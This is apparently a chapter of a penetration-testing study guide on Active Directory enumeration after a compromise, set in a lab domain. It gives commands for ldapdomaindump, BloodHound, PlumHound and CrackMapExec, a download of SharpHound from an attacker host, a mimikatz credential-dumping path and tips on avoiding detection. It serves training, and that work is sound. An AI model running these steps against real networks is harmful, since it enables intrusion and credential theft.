# Post-Compromise Enumeration

After gaining initial access to an Active Directory environment, thorough enumeration is crucial for understanding the domain structure, identifying privilege escalation paths, and planning lateral movement.

## Table of Contents
- [LdapDomainDump](#ldapdomaindump)
- [BloodHound](#bloodhound)
- [PlumHound](#plumhound)
- [PingCastle](#pingcastle)

---

## LdapDomainDump

### Overview
LdapDomainDump creates HTML reports of AD structure by querying LDAP. It's quick, requires valid credentials, and produces human-readable output.

### Prerequisites
- Valid domain credentials
- Network access to DC on port 389 (LDAP) or 636 (LDAPS)

### Basic Usage

```bash
# Create output directory
mkdir marvel.local
cd marvel.local

# Run ldapdomaindump
sudo ldapdomaindump ldaps://IP-DC -u 'MARVEL\fcastle' -p Password1
```

### Output Files

The tool creates several HTML files:

```
domain_computers.html          # All computers in the domain
domain_computers_by_os.html    # Computers grouped by OS
domain_groups.html             # All domain groups
domain_policy.html             # Password and lockout policies
domain_trusts.html             # Domain trust relationships
domain_users.html              # All user accounts
domain_users_by_group.html     # Users grouped by membership
```

### Key Information to Extract

#### From domain_users.html:
- Active user accounts
- Disabled accounts (potential for re-enabling)
- Description fields (often contain passwords!)
- Last logon times
- Password last set dates
- Account flags (never expires, password not required)

#### From domain_computers.html:
- Operating system versions
- Service Pack levels
- Last logon dates (identify inactive machines)
- DNS hostnames

#### From domain_groups.html:
- High-value groups:
  - Domain Admins
  - Enterprise Admins
  - Schema Admins
  - Account Operators
  - Backup Operators
- Custom privileged groups
- Group memberships

#### From domain_policy.html:
- Password complexity requirements
- Minimum password length
- Lockout threshold (important for spray attacks)
- Lockout duration
- Kerberos policy settings

### OPSEC Note
LDAP queries are normal domain activity and generally won't trigger alerts. However, excessive querying or unusual query patterns may be logged.

---

## BloodHound

### Overview
BloodHound visualizes Active Directory relationships and attack paths. It's the most powerful enumeration tool for finding privilege escalation routes.

### Architecture
```
BloodHound Components:
├── Neo4j (Graph database)
├── BloodHound GUI (Visualization)
└── SharpHound/BloodHound-Python (Data collectors)
```

### Installation and Setup

#### 1. Install Neo4j
```bash
sudo apt install neo4j
```

#### 2. Start Neo4j
```bash
sudo neo4j console
```

#### 3. Configure Neo4j
1. Browse to `http://localhost:7474/browser/`
2. Default credentials: `neo4j:neo4j`
3. Set new password (e.g., `neo4j1`)

#### 4. Install BloodHound Legacy
```bash
# Download BloodHound Legacy (required for data collection)
wget https://github.com/SpecterOps/BloodHound-Legacy/releases/download/v4.3.1/BloodHound-linux-x64.zip
unzip BloodHound-linux-x64.zip
cd BloodHound-linux-x64

# Launch BloodHound
./BloodHound --no-sandbox
```

**Login:**
- Database URL: `bolt://localhost:7687`
- Username: `neo4j`
- Password: `neo4j1`

### Data Collection

#### Method 1: BloodHound Python (Remote Collection)
```bash
# Install
sudo pip install bloodhound --break-system-packages

# Collect all data
sudo bloodhound-python -d MARVEL.local -u fcastle -p Password1 -ns IP-DC -c all
```

**Flags:**
- `-d` - Domain name
- `-u` - Username
- `-p` - Password
- `-ns` - Nameserver (DC IP)
- `-c all` - Collect everything

**Output:**
```
computers.json
domains.json
groups.json
users.json
```

#### Method 2: SharpHound (From Windows)
If you have shell access on a domain-joined Windows machine:

```powershell
# Download SharpHound
iwr -uri http://IP-ATK/SharpHound.exe -outfile SharpHound.exe

# Run collection
.\SharpHound.exe -c All

# Output: timestamp_BloodHound.zip
```

### Importing Data

1. In BloodHound GUI, click "Upload Data"
2. Select all JSON files (or the ZIP from SharpHound)
3. Wait for import to complete

### Key Analysis Queries

BloodHound includes pre-built queries. Access them via the "Analysis" tab:

#### Find All Domain Admins
```
MATCH (u:User)-[:MemberOf*1..]->(g:Group {name:"DOMAIN ADMINS@MARVEL.LOCAL"})
RETURN u
```

#### Shortest Path to Domain Admin
```
MATCH p=shortestPath((u:User {name:"FCASTLE@MARVEL.LOCAL"})-[*1..]->(g:Group {name:"DOMAIN ADMINS@MARVEL.LOCAL"}))
RETURN p
```

#### Find Kerberoastable Users
```
MATCH (u:User {hasspn:true})
RETURN u
```

#### Find AS-REP Roastable Users
```
MATCH (u:User {dontreqpreauth:true})
RETURN u
```

#### Find Computers with Unconstrained Delegation
```
MATCH (c:Computer {unconstraineddelegation:true})
RETURN c
```

#### Find Users with DCSync Rights
```
MATCH (u:User)-[:DCSync]->(d:Domain)
RETURN u
```

### Understanding Attack Paths

When BloodHound shows an attack path:

```
USER --[AdminTo]--> COMPUTER --[HasSession]--> ADMIN --[MemberOf]--> DOMAIN ADMINS
```

**This means:**
1. You control USER
2. USER is local admin on COMPUTER
3. ADMIN has an active session on COMPUTER
4. You can steal ADMIN's credentials from COMPUTER
5. ADMIN is a Domain Admin

**Attack Steps:**
1. Get shell as USER
2. Use psexec/wmiexec to access COMPUTER
3. Run mimikatz to dump ADMIN's credentials
4. Use ADMIN's creds to access Domain Controller

### Important Edges to Understand

| Edge | Meaning | Exploitation |
|------|---------|--------------|
| **AdminTo** | Local admin on computer | Can execute code remotely |
| **HasSession** | User logged into computer | Credentials may be in memory |
| **MemberOf** | Group membership | Inherit group permissions |
| **CanRDP** | Can RDP to computer | Remote access possible |
| **CanPSRemote** | Can use PowerShell remoting | Remote execution |
| **ForceChangePassword** | Can reset user's password | Takeover account |
| **GenericAll** | Full control over object | Can modify anything |
| **WriteDacl** | Can modify permissions | Grant yourself rights |
| **WriteOwner** | Can change owner | Take ownership, grant rights |
| **GenericWrite** | Write to some properties | May set SPN, logon script |

---

## PlumHound

### Overview
PlumHound generates reports from BloodHound data, creating prioritized task lists and HTML reports.

### Prerequisites
- BloodHound data imported into Neo4j
- Neo4j running

### Installation

```bash
cd /opt
sudo git clone https://github.com/PlumHound/PlumHound.git
cd PlumHound
sudo pip3 install -r requirements.txt --break-system-packages
```

### Basic Usage

#### Test Run
```bash
sudo python3 PlumHound.py --easy -p neo4j1
```

#### Generate Full Report
```bash
sudo python3 PlumHound.py -x tasks/default.tasks -p neo4j1
```

### View Reports

```bash
cd reports
firefox index.html
```

### Report Types

PlumHound creates prioritized reports:

1. **Quick Wins**
   - Kerberoastable accounts
   - AS-REP Roastable accounts
   - Users with passwords in description
   - Unused accounts with admin rights

2. **Attack Paths**
   - Shortest paths to Domain Admin
   - Shortest paths to specific targets
   - Cross-domain attack paths

3. **Privileged Accounts**
   - All Domain Admins
   - All Enterprise Admins
   - Service accounts with admin rights
   - Users with DCSync rights

4. **Computer Analysis**
   - Computers with unconstrained delegation
   - Computers with old OS versions
   - Computers with admin shares exposed

5. **Group Analysis**
   - High-value groups
   - Nested group memberships
   - Foreign group memberships

### Custom Tasks

Create custom PlumHound tasks in `tasks/custom.tasks`:

```yaml
---
- QueryName: Find_Admins_With_SPNs
  QueryDesc: "Kerberoastable Domain Admins"
  Query: >
    MATCH (u:User)-[:MemberOf*1..]->(g:Group)
    WHERE g.name =~ "(?i).*ADMIN.*" AND u.hasspn = true
    RETURN u.name as Username, u.serviceprincipalnames as SPNs
  Props:
    - Username
    - SPNs
```

---

## PingCastle

### Overview
PingCastle is a Windows-based AD security assessment tool. It's primarily for **internal security teams** to assess their own domains, not typically used in penetration testing.

### Key Features
- Automated security scoring
- Compliance reporting
- Vulnerability identification
- Trend analysis over time

### Why It's Mentioned
While not commonly used in pentests, PingCastle can:
- Help understand what defenders see
- Identify misconfigurations
- Provide a baseline for hardening
- Generate executive-level reports

### Usage Note
**Only use PingCastle on domains you own or have explicit written authorization to assess.**

---

## Enumeration Checklist

After compromise, enumerate in this order:

### 1. Current User Context
```bash
# From Windows shell
whoami
whoami /all
whoami /priv
net user USERNAME /domain
net group "Domain Admins" /domain
```

### 2. Domain Information
```bash
# Domain info
net config workstation

# Domain controllers
nslookup -type=SRV _ldap._tcp.dc._msdcs.DOMAIN

# Trust relationships
nltest /domain_trusts
```

### 3. Users and Groups
```bash
# All users
net user /domain

# All groups
net group /domain

# Specific group members
net group "Domain Admins" /domain
net group "Enterprise Admins" /domain
```

### 4. Computers
```bash
# All domain computers
net group "Domain Computers" /domain

# Find domain controllers
net group "Domain Controllers" /domain
```

### 5. Shares
```bash
# Using CrackMapExec
crackmapexec smb IP-DC --shares -u 'fcastle' -p 'Password1' -d MARVEL.local

# List shares manually
net view \\DC-HOSTNAME
```

### 6. Run Automated Tools
```bash
# LdapDomainDump
ldapdomaindump ldaps://IP-DC -u 'MARVEL\fcastle' -p Password1

# BloodHound
bloodhound-python -d MARVEL.local -u fcastle -p Password1 -ns IP-DC -c all

# PlumHound (after BloodHound)
python3 PlumHound.py -x tasks/default.tasks -p neo4j1
```

---

## Key Things to Look For

### High-Value Targets
- [ ] Domain Admin accounts
- [ ] Enterprise Admin accounts
- [ ] Service accounts with admin rights
- [ ] Users with DCSync permissions
- [ ] Computers with unconstrained delegation
- [ ] Kerberoastable accounts
- [ ] AS-REP Roastable accounts

### Misconfigurations
- [ ] Passwords in description fields
- [ ] Weak password policies
- [ ] Old operating systems
- [ ] Disabled but not deleted admin accounts
- [ ] Overly permissive ACLs
- [ ] Excessive group memberships

### Attack Paths
- [ ] Shortest path to Domain Admin
- [ ] Local admin rights on multiple machines
- [ ] Active sessions of privileged users
- [ ] Computers with stored credentials
- [ ] Exploitable trust relationships

---

## OPSEC Considerations

### Low-Risk Enumeration
✅ **Safe:**
- LDAP queries (normal AD activity)
- Reading group memberships
- Basic user enumeration

### Medium-Risk Enumeration
⚠️ **Moderate:**
- BloodHound collection (generates many LDAP queries)
- Share enumeration
- Service account discovery

### High-Risk Enumeration
❌ **Risky:**
- Aggressive port scanning
- Excessive failed authentication
- Unusual service enumeration patterns

### Best Practices
1. Throttle requests to avoid detection
2. Use domain accounts for enumeration (looks normal)
3. Spread enumeration over time if stealth is required
4. Understand baseline network activity
5. Clean up artifacts after assessment

---

## Common Findings

### Typical Discoveries in Real Environments
1. **Kerberoastable service accounts** with weak passwords
2. **Local admin rights** on multiple workstations
3. **Passwords in AD descriptions** (surprisingly common!)
4. **Excessive Domain Admin membership** (IT staff who don't need it)
5. **Unconstrained delegation** on workstations
6. **Weak password policies** (8 characters, no complexity)
7. **Old operating systems** still in use (Windows Server 2008)

---

## Next Steps

After enumeration:
- Identify the easiest path to Domain Admin
- Look for Kerberoastable accounts → [Post-Compromise Attacks](03-post-compromise-attacks.md)
- Check for token impersonation opportunities
- Plan lateral movement strategy

---

[← Previous: Initial Attack Vectors](01-initial-attack-vectors.md) | [Back to Main](README.md) | [Next: Post-Compromise Attacks →](03-post-compromise-attacks.md)
